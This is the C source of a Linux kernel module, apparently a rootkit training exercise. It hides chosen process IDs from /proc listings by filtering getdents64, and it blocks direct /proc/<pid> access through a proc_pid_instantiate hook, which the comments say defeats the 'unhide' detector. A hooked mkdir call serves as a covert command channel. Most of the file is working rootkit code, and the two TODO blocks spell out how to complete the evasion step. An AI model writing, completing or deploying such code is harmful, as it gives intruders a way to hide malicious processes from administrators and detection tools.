// SPDX-License-Identifier: GPL-2.0
#include <linux/types.h>
#include <linux/dcache.h>
#include <linux/dirent.h>
#include <linux/err.h>
#include <linux/init.h>
#include <linux/kprobes.h>
#include <linux/module.h>
#include <linux/printk.h>
#include <linux/ptrace.h>
#include <linux/slab.h>
#include <linux/spinlock.h>
#include <linux/string.h>
#include <linux/uaccess.h>

#define RK_PREFIX     "rklings."
#define RK_PREFIX_LEN 8
#define RK_PATH_MAX   128
#define RK_TARGET_MAX 32
#define RK_NAME_MAX   64

struct rk_target_list {
	spinlock_t lock;
	char targets[RK_TARGET_MAX][RK_NAME_MAX];
	int count;
};

static struct rk_target_list pid_targets;

static int rk_target_add(struct rk_target_list *list, const char *name)
{
	unsigned long flags;
	int ret = 0;

	spin_lock_irqsave(&list->lock, flags);
	if (list->count >= RK_TARGET_MAX) {
		ret = -ENOSPC;
		goto out;
	}
	strscpy(list->targets[list->count], name, RK_NAME_MAX);
	list->count++;
out:
	spin_unlock_irqrestore(&list->lock, flags);
	return ret;
}

static int rk_target_remove(struct rk_target_list *list, const char *name)
{
	unsigned long flags;
	int i, ret = -ENOENT;

	spin_lock_irqsave(&list->lock, flags);
	for (i = 0; i < list->count; i++) {
		if (strcmp(list->targets[i], name) != 0)
			continue;
		if (i < list->count - 1)
			memmove(&list->targets[i], &list->targets[i + 1],
				(list->count - i - 1) * RK_NAME_MAX);
		list->count--;
		ret = 0;
		break;
	}
	spin_unlock_irqrestore(&list->lock, flags);
	return ret;
}

static bool rk_target_match(struct rk_target_list *list, const char *name)
{
	unsigned long flags;
	bool found = false;
	int i;

	spin_lock_irqsave(&list->lock, flags);
	for (i = 0; i < list->count; i++) {
		if (strcmp(list->targets[i], name) == 0) {
			found = true;
			break;
		}
	}
	spin_unlock_irqrestore(&list->lock, flags);
	return found;
}

/* ---- getdents64 interception (supplied) ----
 * This is the L11 listing filter.  It trims a hidden PID out of the buffer
 * that reading the /proc directory returns, so ps and ls /proc do not print
 * it.  It is a listing filter: it changes what an enumeration returns, not
 * whether a direct /proc/<pid> access resolves.
 */

struct getdents_data {
	void __user *ubuf;
};

static int getdents_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct getdents_data *data;
	struct pt_regs *uregs;

	data = (struct getdents_data *)ri->data;

	/* __x64_sys_getdents64 wraps its args in nested pt_regs */
	uregs = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	if (!uregs)
		return 1;

	data->ubuf = (void __user *)uregs->si;
	return 0;
}

static int getdents_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct getdents_data *data;
	struct linux_dirent64 *d;
	long total, new_total, off;
	char *kbuf;

	data = (struct getdents_data *)ri->data;
	total = regs_return_value(regs);
	if (total <= 0)
		return 0;

	kbuf = kmalloc(total, GFP_ATOMIC);
	if (!kbuf)
		return 0;

	if (copy_from_user(kbuf, data->ubuf, total)) {
		kfree(kbuf);
		return 0;
	}

	off = 0;
	new_total = total;
	while (off < new_total) {
		unsigned short reclen;

		d = (struct linux_dirent64 *)(kbuf + off);
		reclen = d->d_reclen;
		if (reclen < offsetof(struct linux_dirent64, d_name) + 1 ||
		    reclen > new_total - off ||
		    !memchr(d->d_name, '\0',
			    reclen - offsetof(struct linux_dirent64, d_name))) {
			kfree(kbuf);
			return 0;
		}
		if (rk_target_match(&pid_targets, d->d_name)) {
			long remaining = new_total - off - reclen;

			if (remaining > 0)
				memmove(kbuf + off, kbuf + off + reclen,
					remaining);
			new_total -= reclen;
		} else {
			off += reclen;
		}
	}

	if (new_total != total) {
		if (copy_to_user(data->ubuf, kbuf, new_total))
			new_total = -EFAULT;
		regs_set_return_value(regs, new_total);
	}

	kfree(kbuf);
	return 0;
}

static struct kretprobe getdents_probe = {
    .handler = getdents_return,
    .entry_handler = getdents_entry,
    .data_size = sizeof(struct getdents_data),
    .maxactive = 20,
    .kp.symbol_name = "__x64_sys_getdents64",
};

/* ---- proc_pid_instantiate interception (the exercise capability) ----
 * proc_pid_instantiate builds the dentry for one /proc/<pid> directory.  It is
 * a regular kernel function:
 *
 *     struct dentry *proc_pid_instantiate(struct dentry *dentry,
 *                                         struct task_struct *task,
 *                                         const void *ptr);
 *
 * Two different paths reach it, and that is why we hook it rather than the
 * lookup alone:
 *
 *   1. A direct access (cd /proc/<pid>, cat /proc/<pid>/...) resolves the name
 *      through proc_pid_lookup, which calls proc_pid_instantiate.
 *   2. Reading the /proc directory (readdir, which ps and ls use) calls
 *      proc_pid_readdir -> proc_fill_cache -> proc_pid_instantiate for every
 *      task, which caches each /proc/<pid> dentry even when a listing filter
 *      later trims the name out of the returned buffer.
 *
 * A listing filter that only edits the readdir buffer leaves that cached
 * dentry in place, so a later direct access finds it and the lookup is never
 * consulted.  That is the hole unhide drives through: it reads /proc (which
 * caches the dentry) and then chdir()s straight into /proc/<pid>.  Denying at
 * proc_pid_instantiate closes both paths at their one shared source.
 *
 * On a match the function has already populated and cached the dentry.  We
 * unhash it with d_drop so no positive /proc/<pid> dentry stays cached, and
 * return ERR_PTR(-ENOENT).  The direct lookup then reports "no such PID".  The
 * readdir path is left with nothing cached to reach later; the supplied
 * getdents filter is what keeps the name out of the listing itself.
 */

struct proc_instantiate_data {
	struct dentry *dentry;
	bool deny;
};

static int proc_instantiate_entry(struct kretprobe_instance *ri,
				  struct pt_regs *regs)
{
	struct proc_instantiate_data *data;

	data = (struct proc_instantiate_data *)ri->data;
	data->deny = false;

	// TODO 1: decide whether this instantiation must be denied.
	//
	// 1. Read the first argument, the struct dentry *, with
	//    regs_get_kernel_argument(regs, 0).
	//    If it is NULL, return 0: nothing was captured and there is nothing
	//    to deny, and this handler holds no lock and allocated nothing, so
	//    there is nothing to release.
	// 2. Copy dentry->d_name.name (cast to const char *) into a local
	//    RK_NAME_MAX buffer with strscpy.  If strscpy returns a negative
	//    value the name did not fit, so return 0 (again nothing to release).
	// 3. If rk_target_match(&pid_targets, name) is true, save the dentry in
	//    data->dentry and set data->deny = true so the return handler acts.

	return 0;
}

static int proc_instantiate_return(struct kretprobe_instance *ri,
				   struct pt_regs *regs)
{
	struct proc_instantiate_data *data;

	data = (struct proc_instantiate_data *)ri->data;
	if (!data->deny)
		return 0;

	// TODO 2: turn a matched instantiation into a clean miss.
	//
	// On a match the function has already populated and cached
	// data->dentry as a positive dentry.  Call d_drop(data->dentry) to
	// unhash it so no positive entry stays cached, then set the return
	// value to ERR_PTR(-ENOENT) with regs_set_return_value.  The direct
	// lookup then reports "no such PID"; the readdir path keeps no cached
	// dentry to reach later (the getdents filter hides the listed name).
	//
	// There is nothing to free on this path: d_drop only unhashes a dentry
	// the caller still owns and will release itself.

	return 0;
}

static struct kretprobe rk_proc_instantiate_probe = {
    .handler = proc_instantiate_return,
    .entry_handler = proc_instantiate_entry,
    .data_size = sizeof(struct proc_instantiate_data),
    .maxactive = 40,
    .kp.symbol_name = "proc_pid_instantiate",
};

/* ---- mkdir command dispatcher (supplied) ---- */

typedef int (*rk_handler_t)(const char *arg);

struct rk_cmd_entry {
	const char *key;
	rk_handler_t handler;
};

static int cmd_hide_pid(const char *arg)   { return rk_target_add(&pid_targets, arg); }
static int cmd_unhide_pid(const char *arg) { return rk_target_remove(&pid_targets, arg); }

static const struct rk_cmd_entry cmd_table[] = {
	{ "h.i", cmd_hide_pid },
	{ "u.i", cmd_unhide_pid },
};

static int rk_dispatch(const char *name)
{
	const struct rk_cmd_entry *best = NULL;
	int best_len = 0;
	const char *arg;
	int i;

	for (i = 0; i < ARRAY_SIZE(cmd_table); i++) {
		int klen = strlen(cmd_table[i].key);

		if (strncmp(name, cmd_table[i].key, klen) != 0)
			continue;
		if (name[klen] != '\0' && name[klen] != '.')
			continue;
		if (klen > best_len) {
			best = &cmd_table[i];
			best_len = klen;
		}
	}

	if (!best)
		return -ENOENT;

	arg = name[best_len] == '.' ? name + best_len + 1 : NULL;
	return best->handler(arg);
}

struct rk_mkdir_data {
	int result;
	bool intercepted;
};

static int rk_mkdir_do_entry(struct kretprobe_instance *inst,
			     const char __user *pathname)
{
	struct rk_mkdir_data *data;
	char buf[RK_PATH_MAX];
	long copied;

	data = (struct rk_mkdir_data *)inst->data;
	data->intercepted = false;

	copied = strncpy_from_user(buf, pathname, sizeof(buf));
	if (copied <= 0)
		return 0;

	if (strncmp(buf, RK_PREFIX, RK_PREFIX_LEN) != 0)
		return 0;

	data->result = rk_dispatch(buf + RK_PREFIX_LEN);
	data->intercepted = true;

	put_user('\0', (char __user *)pathname);
	return 0;
}

static int rk_mkdir_entry_mkdir(struct kretprobe_instance *inst,
				struct pt_regs *regs)
{
	struct pt_regs *uregs;

	uregs = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	if (!uregs)
		return 0;
	return rk_mkdir_do_entry(inst, (const char __user *)uregs->di);
}

static int rk_mkdir_entry_mkdirat(struct kretprobe_instance *inst,
				  struct pt_regs *regs)
{
	struct pt_regs *uregs;

	uregs = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	if (!uregs)
		return 0;
	return rk_mkdir_do_entry(inst, (const char __user *)uregs->si);
}

static int rk_mkdir_return(struct kretprobe_instance *inst,
			   struct pt_regs *regs)
{
	struct rk_mkdir_data *data;

	data = (struct rk_mkdir_data *)inst->data;
	if (data->intercepted)
		regs_set_return_value(regs, (unsigned long)(long)data->result);
	return 0;
}

static struct kretprobe rk_mkdir_probe = {
    .kp.symbol_name = "__x64_sys_mkdir",
    .entry_handler = rk_mkdir_entry_mkdir,
    .handler = rk_mkdir_return,
    .data_size = sizeof(struct rk_mkdir_data),
    .maxactive = 8,
};

static struct kretprobe rk_mkdirat_probe = {
    .kp.symbol_name = "__x64_sys_mkdirat",
    .entry_handler = rk_mkdir_entry_mkdirat,
    .handler = rk_mkdir_return,
    .data_size = sizeof(struct rk_mkdir_data),
    .maxactive = 8,
};

/* ---- module lifecycle ---- */

static int __init rk_init(void)
{
	int ret;

	spin_lock_init(&pid_targets.lock);

	ret = register_kretprobe(&getdents_probe);
	if (ret)
		return ret;

	ret = register_kretprobe(&rk_proc_instantiate_probe);
	if (ret)
		goto fail_proc;

	ret = register_kretprobe(&rk_mkdir_probe);
	if (ret)
		goto fail_mkdir;

	ret = register_kretprobe(&rk_mkdirat_probe);
	if (ret)
		goto fail_mkdirat;

	pr_info("rklings: loaded\n");
	return 0;

fail_mkdirat:
	unregister_kretprobe(&rk_mkdir_probe);
fail_mkdir:
	unregister_kretprobe(&rk_proc_instantiate_probe);
fail_proc:
	unregister_kretprobe(&getdents_probe);
	return ret;
}

static void __exit rk_exit(void)
{
	pr_info("rklings: unloaded\n");
	unregister_kretprobe(&rk_mkdirat_probe);
	unregister_kretprobe(&rk_mkdir_probe);
	unregister_kretprobe(&rk_proc_instantiate_probe);
	unregister_kretprobe(&getdents_probe);
}

module_init(rk_init);
module_exit(rk_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Hide a PID from direct /proc access");
